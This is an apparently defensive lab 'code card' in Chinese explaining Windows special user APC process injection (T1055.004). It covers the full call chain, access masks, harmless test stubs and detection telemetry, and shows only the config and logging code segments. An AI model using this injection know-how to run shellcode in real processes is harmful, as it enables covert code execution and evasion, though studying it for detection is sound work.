# 特殊用户 APC 注入（R-C2X-149）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`ntdll.dll` 运行时导出解析、MSVC 19.3x（VS 2022 17.x 工具集） ｜ 前提与权限：仅对靶场自建可告警靶进程；`OpenProcess` 需 `PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ`，`OpenThread` 需 `THREAD_SET_CONTEXT`；目标线程必须可告警且在提前触发分支另需 `THREAD_SUSPEND_RESUME`；同架构 ｜ 动作：`OpenProcess` → `VirtualAllocEx` + `WriteProcessMemory`（回读校验）写入 APC 例程或整段 shellcode → `VirtualProtectEx` + `FlushInstructionCache` → `OpenThread(THREAD_SET_CONTEXT)` → `QueueUserAPC` / `NtQueueApcThread` / `NtQueueApcThreadEx(..., QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC=1)` / `QueueUserAPC2` 入队 → 目标线程进入可告警等待时投递执行（可选 `SuspendThread → 入队 → ResumeThread`）→ 入队成功保留远程页，失败分支回滚释放 ｜ 占位符：`<TARGET_PID>`、`<TARGET_TID>`、`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-149 的完整可编译 C++17 单文件实现，源码保存为 `特殊用户APC注入.cpp`（UTF-8 无 BOM）。程序面向防守方与学习者，在隔离靶场中演示**用户态 APC（含特殊用户 APC）**的入队、可告警投递、参数传递与失败分支：向 `<TARGET_PID>` 的自建靶进程写入自备无害测试桩，对 `<TARGET_TID>` 线程排队 APC，并观察目标线程进入可告警等待后由 `ntdll!KiUserApcDispatcher` 调用 APC 例程的行为与系统遥测。程序不创建远程线程、不改写目标线程上下文、不绕过可告警前提、不注入系统关键进程或 PPL/ACG 进程。

「特殊用户 APC」在本卡中特指 `NtQueueApcThreadEx` 第二参数取 `QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC`（`1`）时排入的 user-mode special APC（Windows 10 1709 / build 16299 起提供），以及较新 Windows 11 上 `QueueUserAPC2` 对应的 special user-mode APC 入口；与 `QueueUserAPC` 排入的普通用户 APC、`NtQueueApcThread` 三参数普通用户 APC 并列对照。四类路径的**共同前提**都是目标线程进入可告警等待或由加载器派发初始 APC；特殊标志并不取消可告警要求，也不绕过句柄权限检查。关于 `NtQueueApcThreadEx` 第二参数在不同公开资料中的命名（`ApcReserveHandle` / `USER_APC_OPTION` / flags）与 `QueueUserAPC2` 的最低构建与头文件声明，本卡按库内归档的 Atomic Red Team `T1055.004` 源码（`NtQueueApcThreadEx.go` 第 48–52、137 行）与 MSDN `QueueUserAPC` 备注编写，调用约定细节标注为**写卡时按目标 SDK 核对、未实机验证**。

安全边界：所有示例只用本机回环与占位符，不写真实 C2 地址、公网 IP、真实域名、令牌、凭据或密钥；`<SHELLCODE_FILE>` 只放自备无害测试桩（如 `31 C0 C3` 即 `xor eax,eax; ret`，或仅自增远程计数标记并 `ret` 的 9 字节桩），不提交任何二进制、日志或配置。`--layout stub` 在目标私有页写入一个自增计数标记并正常返回，供读者用 `ReadProcessMemory` 回读确认「已投递」这一事实；这条路径只做无害标记，不执行外来代码。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」；写法与详尽注释按 [写作规范](../../../../项目文档/写作规范.md)。机制与上游出处见 [QueueUserAPC 文档](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/processthreadsapi/nf-processthreadsapi-queueuserapc.md)、[Asynchronous Procedure Calls](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-win32/desktop-src/Sync/asynchronous-procedure-calls.md)、[T1055.004 原子测试与源码](../../../../检测响应/内存驻留与进程执行/AtomicRedTeam/atomics/T1055.004/src/x64/NtQueueApcThreadEx.go)、[T1055 进程注入子技术对照](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 与 [注入变体](../../../../二进制/漏洞利用与开发/Shellcode命令卡/注入变体.md)；普通用户 APC 的相近实现另见 [QueueUserAPC 注入（R-C2X-17）](../../../../检测响应/免杀与终端规避/代码卡/注入/QueueUserAPC注入.md)。

证据状态：**文档核对**。源码按 Win32 文档、库内归档源码与 D02 约定静态撰写，**未编译、未运行、未采集实机 Sysmon/ETW 事件**；库内关于 `NtQueueApcThreadEx` 特殊用户 APC 的事实来自 Atomic Red Team 归档 Go 源码与关联说明，不写成靶场实测。

### 调用链关键约定与易错点

1. **进程与线程权限句柄**。`OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION|PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ, FALSE, <TARGET_PID>)` 的掩码为 `0x1038`：`0x1000` 仅用于 `QueryFullProcessImageNameW` 的系统关键进程护栏，`0x8`/`0x20`/`0x10` 分别服务 `VirtualAllocEx`/`WriteProcessMemory` 与写入回读校验；不请求 `PROCESS_CREATE_THREAD` 或 `PROCESS_ALL_ACCESS`，因此 Sysmon 10 的 `GrantedAccess` 为 `0x1038` 而非高掩码。`OpenThread` 基础取 `THREAD_SET_CONTEXT`(`0x10`) | `THREAD_QUERY_LIMITED_INFORMATION`(`0x800`) = `0x0810`（后者用于 `GetProcessIdOfThread` 核验 TID 属于 `<TARGET_PID>`）；`--early-trigger` 另加 `THREAD_SUSPEND_RESUME`(`0x2`)，`--wait-ms > 0` 另加 `SYNCHRONIZE`(`0x00100000`)。TID 不是全局持久标识，校验所属 PID 后仍存在线程退出与 TID 复用的竞态。
2. **内存写入与保护切换**。`VirtualAllocEx` 先以 `MEM_COMMIT|MEM_RESERVE` + `PAGE_READWRITE` 申请私有页，`WriteProcessMemory` 写入整段 shellcode 或 APC 桩，`ReadProcessMemory` 逐字节回读校验，随后 `VirtualProtectEx` 改 `PAGE_EXECUTE_READ`（`--protect rwx` 时直接申请 `PAGE_EXECUTE_READWRITE` 并跳过二次改保护），最后 `FlushInstructionCache`。目标页为 `MEM_PRIVATE` + `MEM_COMMIT`，不产生 Sysmon 7 模块加载；ACG/CFG 进程会拒绝动态代码页，本卡不做绕过。
3. **两种载荷布局与 x64 参数约定**。`--layout direct` 把 `<SHELLCODE_FILE>` 的内容直接当 APC 例程：`QueueUserAPC` 的 `PAPCFUNC` 签名为 `VOID CALLBACK(ULONG_PTR)`，x64 Microsoft ABI 下 `RCX` = `dwData`（本卡传远程基址）；`NtQueueApcThread`/`NtQueueApcThreadEx` 的 `PKNORMAL_ROUTINE(NormalContext, SystemArgument1, SystemArgument2)` 使 `RCX`/`RDX`/`R8` 依次对应三个参数；`QueueUserAPC2` 的第二数据参数落在 `RDX`（签名与最低构建以目标 SDK 核对）。`--layout stub` 写入 9 字节无害桩 `48 83 05 08 00 00 00 01 C3`（`add qword ptr [rip+8], 1; ret`）并在页偏移 `0x10` 放 8 字节计数标记，`RCX` 传 `base+0x10` 演示参数传递；APC 例程正常 `ret` 后目标线程恢复原流程，原等待函数返回 `WAIT_IO_COMPLETION`(`0x80`)，**不会**结束线程。
4. **五条入队路径与版本门槛**。① `qua`：`QueueUserAPC(apcRoutine, hThread, (ULONG_PTR)arg)`，返回 `DWORD` 非 0 表示已入队，失败取 `GetLastError()`；② `ntq`：`NtQueueApcThread(hThread, apcRoutine, arg1, arg2, arg3)`，返回 `NTSTATUS`；③ `ntqx`：`NtQueueApcThreadEx(hThread, QUEUE_USER_APC_FLAGS_NONE(0), ...)`，等价普通 APC，需 Win10 1709+（build ≥16299）；④ `ntqx-special`（本卡核心）：`NtQueueApcThreadEx(hThread, QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC(1), ...)` 建立特殊用户 APC，库内 Atomic Red Team `NtQueueApcThreadEx.go` 第 137 行即以第二参数 `1` 调用该函数；⑤ `qua2`：较新 Win11 的 `QueueUserAPC2`（special user-mode APC，增加第二数据参数），按导出是否存在与 build ≥22000 门禁执行，未在实机验证。微软 [QueueUserAPC 文档](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/processthreadsapi/nf-processthreadsapi-queueuserapc.md) 明确不推荐跨进程排队 APC（DLL 重定位、位数不同会崩溃），本卡只在同架构隔离靶场用于机制观察。
5. **可告警等待是投递前提**。用户态 APC 仅在目标线程调用 `SleepEx(..., TRUE)`、`WaitForSingleObjectEx(..., TRUE)`、`WaitForMultipleObjectsEx(..., TRUE)`、`MsgWaitForMultipleObjectsEx(..., MWMO_ALERTABLE)`、`SignalObjectAndWait` 进入可告警等待，或主动调用 `NtTestAlert` 时派发；普通 `Sleep`/`WaitForSingleObject` 不派发。同一线程 APC 队列按 FIFO 处理，全部处理完原等待才返回 `WAIT_IO_COMPLETION`；在 APC 例程内再做可告警等待会递归派发并可能栈溢出。等待在入队前已满足时 APC 仍留在队列，等下一次可告警等待才执行。
6. **提前触发与 Early Bird 的边界**。`--early-trigger` 按 `SuspendThread → 入队 → ResumeThread` 执行，并需 `THREAD_SUSPEND_RESUME`；它对**已运行线程**只改变入队时机，恢复后仍须该线程进入可告警等待才会投递，挂起次数守恒由 `ResumeGuard` 在异常路径兜底。Early Bird 变体是调用方以 `CREATE_SUSPENDED` 新建进程、对主线程入队再 `ResumeThread`，由加载器在进程入口前派发初始 APC，不依赖目标主动调用 `SleepEx`；本卡不实现 Early Bird，避免把「挂起/恢复」误当成绕过可告警前提。
7. **失败分支判读**。`QueueUserAPC` 返回 0 时必须取 `GetLastError()`：`ERROR_ACCESS_DENIED`(`5`)→`E_PERM`(`4`)、`ERROR_INVALID_HANDLE`(`6`)→`E_NOT_FOUND`(`1`)、`ERROR_GEN_FAILURE`(`31`，线程正在终止)→`E_INTERNAL`(`2`)；`Nt*` 返回负 `NTSTATUS` 时按 `STATUS_ACCESS_DENIED`(`0xC0000022`)、`STATUS_INVALID_HANDLE`(`0xC0000008`)、`STATUS_INVALID_PARAMETER`(`0xC000000D`)、`STATUS_NOT_SUPPORTED`(`0xC00000BB`) 分类。线程一直无可告警等待则 APC 挂起直到下一次告警；线程经 `ExitThread`/`TerminateThread` 退出则队列被丢弃。入队成功 **≠ 已执行**：`QueueUserAPC` 只表示入队，不能在入队后立即 `VirtualFreeEx`，否则后续投递会访问冲突；本卡在入队成功后有意保留远程页，释放由销毁靶进程或恢复快照完成。
8. **架构、护栏与检测面摘要**。`static_assert(sizeof(void*) == 8)` 并用动态解析的 `IsWow64Process2` 核对注入端与目标有效机器类型均为 `IMAGE_FILE_MACHINE_AMD64`(`0x8664`)；拒绝 PID 0/4、当前进程及 `System`/`smss.exe`/`csrss.exe`/`wininit.exe`/`services.exe`/`lsass.exe`/`winlogon.exe`/`svchost.exe`/`fontdrvhost.exe`/`sihost.exe`。防守侧重点：Sysmon 10（`ProcessAccess`，`GrantedAccess=0x1038` 与 `0x0810`）、EDR/ETW-TI 的跨进程 `NtQueueApcThreadEx` 队列遥测、目标线程 RIP 落在 `MEM_PRIVATE` 私有页；**Sysmon 8（`CreateRemoteThread`）不覆盖 APC**，不能凭无事件 8 判无注入。ATT&CK `T1055.004`（Asynchronous Procedure Call）。

## 配置、占位符与日志

占位符只列本卡用到的 D02 项；`<TARGET_TID>` 按需求行与 D02 第 2.1 节命名规则在卡内声明（D02 第 2.5 节固定表暂未收录，写卡时回填），默认值 `4321` 与 `<TARGET_PID>` 默认值 `1234` 一样仅作示意，运行前须确认自建靶进程及其可告警线程的实际 ID：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，D02 默认 `1234`；避开 PID 0/4 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 自建可告警靶进程 PID；0、4、当前进程 PID 或系统关键进程被拒绝 |
| `<TARGET_TID>` | uint32，卡级默认 `4321`；卡内声明，D02 第 2 节写卡时回填 | `target_tid` | `CSKF_TARGET_TID` | `CSKF_TARGET_TID_DEFAULT` | `--tid` | 目标进程内线程 ID；0、当前线程 ID 或不属于 `<TARGET_PID>` 的 TID 被拒绝 |
| `<SHELLCODE_FILE>` | path，D02 默认 `./payload/shellcode.bin`；1 B–16 MiB，≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件；读取时校验大小与字节数 |
| `<CONFIG_FILE>` | path，D02 默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认值；显式指定不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层对象，拒绝重复键 |
| `<LOG_LEVEL>` | enum，D02 默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

本卡自有程序选项（命令行专有，不是 D02 占位符）：`--queue-api qua|ntq|ntqx|ntqx-special|qua2`（默认 `qua`，`ntqx-special` 为特殊用户 APC 主路径）、`--layout direct|stub`（默认 `direct`）、`--protect rx|rwx`（默认 `rx`）、`--early-trigger`（`SuspendThread → 入队 → ResumeThread`）、`--wait-ms 0..600000`（默认 `0`，仅等待目标线程对象终止，不等待 APC 执行）、`--selftest`（只读配置与桩文件自检，不打开进程/线程）、`--help`。四层合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏；JSON/环境变量字段类型不符退出 3（`E_VERIFY`），数值越界、枚举非法或命令行格式错误退出 1（`E_ARG`），显式 `--config`/`CSKF_CONFIG` 不存在退出 1（`E_ARG`）、被拒退出 4（`E_PERM`），JSON 语法错误/BOM/非 UTF-8/重复键/顶层非对象/超 1 MiB 退出 3（`E_JSON`）。

隔离靶场 `cskf.json` 示例（只含本卡字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "target_pid": 1234,
  "target_tid": 4321,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用，`target_pid` 与 `target_tid` 换成自建靶进程及其可告警线程的实际值；`shellcode_file` 指向自备无害测试桩；不含真实地址、凭据与密钥，测试后删除，不提交入库。
检测/噪声：读取本文件不产生目标侧改动；`config.loaded` 只记 PID、TID、入队路径、布局、保护模式与日志级别，不打印配置原文或桩字节；未知字段忽略并只在 `WARN` 记字段名，不打印字段值。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `specialapc`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.default_missing`、`config.unknown_field`、`payload.loaded`、`selftest.begin`、`selftest.ok`、`fatal`、`guard.critical`、`openprocess.ok`、`arch.ok`、`openthread.ok`、`alloc.ok`、`write.ok`、`verify.ok`、`protect.ok`、`flush.ok`、`api.resolved`、`thread.suspended`、`thread.resumed`、`apc.queued`、`apc.queue_fail`、`apc.delivered`、`apc.pending`、`apc.ok`、`thread.exited`、`apc.wait_timeout`、`cleanup.freed`。以下为虚构的成功流程日志示例（时间戳、PID、TID 均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"specialapc","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 tid=4321 api=ntqx-special layout=stub protect=rx wait_ms=1000 log_level=INFO json_loaded=1"}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"specialapc","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"test stub loaded","bytes":3}
{"ts":"2026-12-23T08:00:00.145Z","level":"INFO","component":"specialapc","event":"openprocess.ok","session_id":"","task_id":"","rc":0,"msg":"target process opened: pid=1234 granted=0x1038"}
{"ts":"2026-12-23T08:00:00.150Z","level":"INFO","component":"specialapc","event":"arch.ok","session_id":"","task_id":"","rc":0,"msg":"architecture matched: self=0x8664 target=0x8664"}
{"ts":"2026-12-23T08:00:00.160Z","level":"INFO","component":"specialapc","event":"write.ok","session_id":"","task_id":"","rc":0,"msg":"remote stub written and verified","bytes":24}
{"ts":"2026-12-23T08:00:00.165Z","level":"INFO","component":"specialapc","event":"apc.queued","session_id":"","task_id":"","rc":0,"msg":"special user APC queued: api=ntqx-special flags=1"}
{"ts":"2026-12-23T08:00:00.300Z","level":"INFO","component":"specialapc","event":"apc.delivered","session_id":"","task_id":"","rc":0,"msg":"stub marker observed: delivery confirmed","bytes":8}
{"ts":"2026-12-23T08:00:00.301Z","level":"INFO","component":"specialapc","event":"apc.ok","session_id":"","task_id":"","rc":0,"msg":"queue finished; remote page intentionally kept"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c . verify.jsonl` 校验；`apc.delivered` 只在 `--layout stub --wait-ms > 0` 且回读标记 ≥1 时出现。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 不含桩字节、绝对地址、令牌或凭据；`bytes` 只记桩文件大小、实际写入字节数或标记读取长度。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 通过；入队调用成功（无论目标线程后续是否投递，见失败分支） |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值、数值越界、枚举非法、显式 `--config` 不存在或读到目录；PID 0/4/当前进程/系统关键进程、TID 0/当前线程/不属于目标 PID；`ERROR_INVALID_HANDLE`(6) 或 `STATUS_INVALID_HANDLE` |
| 2 | `E_INTERNAL` | `CreateFileW`/`ReadFile` 的非常见 I/O 错误、`VirtualAllocEx`/`WriteProcessMemory` 的非权限失败、`ERROR_GEN_FAILURE`(31，线程正在终止)、`SuspendThread` 失败、其他负 `NTSTATUS` 与未预期 C++ 异常 |
| 3 | `E_JSON` / `E_VERIFY` / `E_VERSION` | 配置 JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB、尾随内容（`E_JSON`）；JSON/环境字段类型不符、非 x64、目标架构不匹配、回读校验不符、`QueueUserAPC2` 导出或 `NtQueueApcThreadEx` 所需构建不满足（`E_VERIFY`/`E_VERSION`） |
| 4 | `E_PERM` | `OpenProcess`/`OpenThread`/`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`QueueUserAPC` 返回 `ERROR_ACCESS_DENIED`(5) 或 `STATUS_ACCESS_DENIED`，以及显式配置文件读取被拒 |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS 特殊用户APC注入.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `特殊用户APC注入.exe`，编译产物不提交）。

校验：`特殊用户APC注入.exe --selftest`（只读核对四层配置、桩文件与日志格式，不打开进程/线程、不改内存；期望 `stdout` 输出 `selftest ok: ... no_target_touch=1`、退出 0，`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；非法参数/配置退出 1 或 3）。

## 代码单元

源码按职责分为 10 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行段标注注释）即得可由 `构建：` 命令编译的单文件程序 `特殊用户APC注入.cpp`。注释按 [写作规范](../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向；所有默认地址与占位值仅作隔离靶场示意。

### 1. 文件头、编译期开关、配置结构与全局状态

本段给出 `特殊用户APC注入.cpp` 的编译前提、头文件集合、D02 编译期默认宏、APC 版本门槛常量、`Options` 配置结构、`JsonMember` / `TargetSession` 共享结构和 `CardError` 受控错误类型。所有全局状态位于当前 EXE 映像中，不写入目标进程。

```cpp
// 特殊用户APC注入.cpp 第 1/10 段：文件头、编译期开关、配置结构与全局状态
// 特殊用户 APC 注入 —— R-C2X-149 源文件头（仅隔离靶场自建可告警靶进程）
// 用途：演示 QueueUserAPC / NtQueueApcThread / NtQueueApcThreadEx(特殊用户 APC) /
//       QueueUserAPC2 五条用户态 APC 入队路径，以及可告警等待、提前触发与失败分支。
// 输入：--config/CSKF_CONFIG（D02 四层配置）、--pid、--tid、--shellcode、
//       --queue-api、--layout、--protect、--early-trigger、--wait-ms、--selftest。
// 依赖：Windows SDK 10.0.22621、kernel32.lib、MSVC 19.3x x64；ntdll 导出运行时解析。
// 输出：stderr 上 D02 第 4 节 JSON Lines 日志；退出码 0–4 按 D02 第 5.1 节。
// 安全：不写真实地址/凭据/密钥，不创建远线程，不绕过可告警前提，不针对系统关键进程。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Win10 1709 基线：NtQueueApcThreadEx 与 IsWow64Process2 所在版本
#endif
#include <windows.h>
#include <winnt.h>
#include <algorithm>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwctype>
#include <ctime>
#include <exception>
#include <map>
#include <string>
#include <utility>
#include <vector>
namespace {
static_assert(sizeof(void*) == 8, "本卡按 x64 Microsoft ABI 编写，须以 x64 工具集编译");
// D02 第 2.1 节编译期默认宏：仅为隔离靶场示意值，不含真实地址、主机或凭据。
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234
#endif
#ifndef CSKF_TARGET_TID_DEFAULT
#define CSKF_TARGET_TID_DEFAULT 4321
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
// 配置与载荷上限：1 MiB 为 D02 配置上限，16 MiB 为 D02 桩文件上限，260 为 Windows 路径上限。
constexpr DWORD kMaxCfgBytes = 1048576, kMaxShellcodeBytes = 16777216, kMaxPathChars = 260;
constexpr DWORD kWaitIoCompletion = 0x80;  // 可告警等待因投递 APC 而返回的状态码
// NtQueueApcThreadEx 第二参数取值（库内 AtomicRedTeam T1055.004/src/x64/NtQueueApcThreadEx.go 第 48–52 行）。
constexpr ULONG_PTR kApcFlagsNone = 0, kApcFlagsSpecialUserApc = 1;
constexpr DWORD kBuildWin10Rs3 = 16299, kBuildWin11 = 22000;  // 1709 与 Win11 构建门槛
// 常见 NTSTATUS 常量：Nt* 入队失败时按 D02 退出码分类，不直接打印原始数值以外的文本。
constexpr NTSTATUS kStatusAccessDenied = static_cast<NTSTATUS>(0xC0000022L);
constexpr NTSTATUS kStatusInvalidHandle = static_cast<NTSTATUS>(0xC0000008L);
constexpr NTSTATUS kStatusInvalidParameter = static_cast<NTSTATUS>(0xC000000DL);
constexpr NTSTATUS kStatusNotSupported = static_cast<NTSTATUS>(0xC00000BBL);
// JsonKind：最小 JSON 解析器的值类型标记，用于区分字符串与数字/布尔/null，便于类型校验。
enum class JsonKind { String, Number, Bool, Null };
struct JsonMember { JsonKind kind = JsonKind::Null; std::string text; };
// Options：四层合并后的最终运行参数；默认值即 D02 编译期宏的隔离靶场默认值。
struct Options {
    DWORD targetPid = CSKF_TARGET_PID_DEFAULT;      // <TARGET_PID>
    DWORD targetTid = CSKF_TARGET_TID_DEFAULT;      // <TARGET_TID>（卡级扩展）
    std::wstring shellcodePath = L"./payload/shellcode.bin";  // <SHELLCODE_FILE>，由 UTF-8 宏值转宽字符
    std::string logLevel = CSKF_LOG_LEVEL_DEFAULT;  // <LOG_LEVEL>
    std::string configPath = CSKF_CONFIG_DEFAULT;   // <CONFIG_FILE> 入口
    std::string queueApi = "qua", layout = "direct", protect = "rx";
    bool earlyTrigger = false, selftest = false, help = false;
    DWORD waitMs = 0;
    bool jsonLoaded = false;
};
// 受控错误：code 为 D02 第 5.1 节退出码（0–4），shortCode 为第 5.2 节短码；detail 写入 fatal 日志 err 字段。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d)
        : code(c), shortCode(sc), detail(std::move(d)) {}
};
int g_logLevel = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
```
条件：见卡头前提；本段另需 x64 MSVC 19.3x 与 Windows SDK 10.0.22621 编译，仅当前进程内声明静态存储。
检测/噪声：无独立行为，随主流程（配置合并、目标句柄打开与入队）触发；本段只有编译期声明，不产生文件、进程或内存事件。

### 2. 日志级别、JSON Lines 输出与 Win32 文本辅助

本段实现 `stderr` 上的 D02 JSON Lines 日志与字符转换辅助：`levelOf` 解析日志级别，`jsonEscape` 转义文本，`utcNow` 生成 UTC 毫秒时间戳，`emitLog` 按阈值输出固定字段与可选字段，`utf8FromWide` / `wideFromUtf8` 处理 `wmain` 与 Win32 宽字符路径，`winErr` / `ntErr` 统一格式化错误码。

```cpp
// 特殊用户APC注入.cpp 第 2/10 段：日志级别、JSON Lines 输出与 Win32 文本辅助
// levelOf：级别名映射为 0..3 阈值；输入配置名，返回 -1 表示非法枚举，调用方按 E_ARG 拒绝。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与控制字符，输出不含外层引号；UTF-8 多字节原样保留。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：取系统时钟生成 RFC 3339 UTC 毫秒时间戳（带 Z）；日志为 UTF-8 无 BOM 的 JSON Lines。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{}; gmtime_s(&utc, &sec);
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：按 D02 第 4 节向 stderr 写一行 JSON Lines；低于阈值直接返回，写失败不影响退出码。
// 固定字段每行必出，session_id/task_id 恒空串，不新增扩展字段；msg/err 截断 256 字符。
void emitLog(int lvl, const char* levelName, const char* event, int rc,
             const std::string& msg, const char* err = nullptr, long long bytes = -1,
             long long durationMs = -1) {
    if (lvl < g_logLevel) return;
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"specialapc\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    if (err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// utf8FromWide：把 wmain 的 UTF-16 参数转为 UTF-8；转换失败返回空串由调用方按参数错误处理。
std::string utf8FromWide(const wchar_t* w) {
    if (!w || !*w) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w, -1, nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string s(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w, -1, &s[0], n, nullptr, nullptr);
    s.resize(static_cast<size_t>(n - 1));
    return s;
}
// wideFromUtf8：把 UTF-8 配置路径转为 UTF-16 供 CreateFileW 使用；空串或转换失败返回空 wstring。
std::wstring wideFromUtf8(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, &w[0], n);
    w.resize(static_cast<size_t>(n - 1));
    return w;
}
// winErr / ntErr：固定十进制或十六进制文本，不调用 FormatMessage 以避免本地化差异。
std::string winErr(DWORD e) {
    char b[64]; std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
std::string ntErr(NTSTATUS st) {
    char b[64]; std::snprintf(b, sizeof(b), "NTSTATUS 0x%08lx", static_cast<unsigned long>(st));
    return b;
}
```
条件：见卡头前提；本段另需 `stderr` 可写；`emitLog` 写失败不改变流程与退出码，日志不含桩字节、绝对地址或凭据。
